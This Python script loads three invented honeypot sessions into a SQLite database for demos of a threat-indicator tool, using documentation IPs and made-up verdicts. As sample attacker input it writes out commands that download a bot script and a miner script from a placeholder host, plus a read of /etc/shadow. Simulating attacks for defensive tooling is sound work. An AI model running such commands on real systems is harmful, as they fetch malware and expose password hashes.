"""Load three invented SAMPLE sessions for demos. Safe to run again.

IPs are documentation addresses and the verdicts are made up. No API is called.
Run from the project folder: python3 sample/load_samples.py
"""
import hashlib
import json
import os
import sqlite3
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "ingestion"))
from reconstruct import extract_indicators, save  # noqa: E402

SOURCE = "sample data"
SAMPLES = [  # id, ip, country, lat, lon, command
    ("SAMPLE-01", "192.0.2.10", "DE", 52.52, 13.40, "wget http://sample.invalid/bot.sh"),
    ("SAMPLE-02", "198.51.100.20", "BR", -23.55, -46.63, "curl http://sample.invalid/miner.sh"),
    ("SAMPLE-03", "203.0.113.30", "JP", 35.68, 139.69, "cat /etc/shadow"),
]


def load(path):
    db = sqlite3.connect(path)
    db.executescript("""
        CREATE TABLE IF NOT EXISTS sessions(session_id TEXT PRIMARY KEY, src_ip TEXT,
          started_at TEXT, ended_at TEXT);
        CREATE TABLE IF NOT EXISTS events(id INTEGER PRIMARY KEY, session_id TEXT,
          timestamp TEXT, event_type TEXT, raw_json TEXT);
        CREATE TABLE IF NOT EXISTS indicators(indicator TEXT, type TEXT, source TEXT,
          score INTEGER, tags TEXT, verdict TEXT, last_seen TEXT, PRIMARY KEY(indicator, type));
        CREATE TABLE IF NOT EXISTS geo(indicator TEXT PRIMARY KEY, country TEXT,
          lat REAL, lon REAL, asn TEXT);""")
    for number, (sid, ip, country, lat, lon, command) in enumerate(SAMPLES):
        steps = [("session.connect", {"src_ip": ip}),
                 ("login.failed", {"username": "root"}),
                 ("login.success", {"username": "pi"}),
                 ("command.input", {"input": command})]
        if "http" in command:
            steps.append(("session.file_download", {
                "url": command.split()[-1],
                "shasum": hashlib.sha256(sid.encode()).hexdigest()}))
        steps.append(("session.closed", {}))
        events = [{"eventid": "cowrie." + kind, "session": sid,
                   "timestamp": f"2026-12-24T{8 + number:02}:00:{i:02}.000000Z", **extra}
                  for i, (kind, extra) in enumerate(steps)]
        with db:
            db.execute("DELETE FROM events WHERE session_id=?", (sid,))
            db.execute("INSERT OR REPLACE INTO sessions(session_id,src_ip,started_at,ended_at) "
                       "VALUES(?,?,?,?)",
                       (sid, ip, events[0]["timestamp"], events[-1]["timestamp"]))
            db.executemany("INSERT INTO events(session_id,timestamp,event_type,raw_json) "
                           "VALUES(?,?,?,?)",
                           [(sid, e["timestamp"], e["eventid"], json.dumps(e)) for e in events])
        found = extract_indicators(events)
        save(db, sid, events, found)
        with db:
            for kind, value in found:
                tags = f"country={country}; invented" if kind == "ip" else "invented"
                db.execute("INSERT OR REPLACE INTO indicators VALUES(?,?,?,?,?,?,?)",
                           (value, kind, SOURCE, None, tags, "malicious", events[0]["timestamp"]))
            db.execute("INSERT OR REPLACE INTO geo VALUES(?,?,?,?,?)",
                       (ip, country, lat, lon, "sample"))
    db.close()


if __name__ == "__main__":
    load(os.environ.get("TRAPX_DB", "replay.db"))
    print(f"loaded {len(SAMPLES)} SAMPLE sessions")
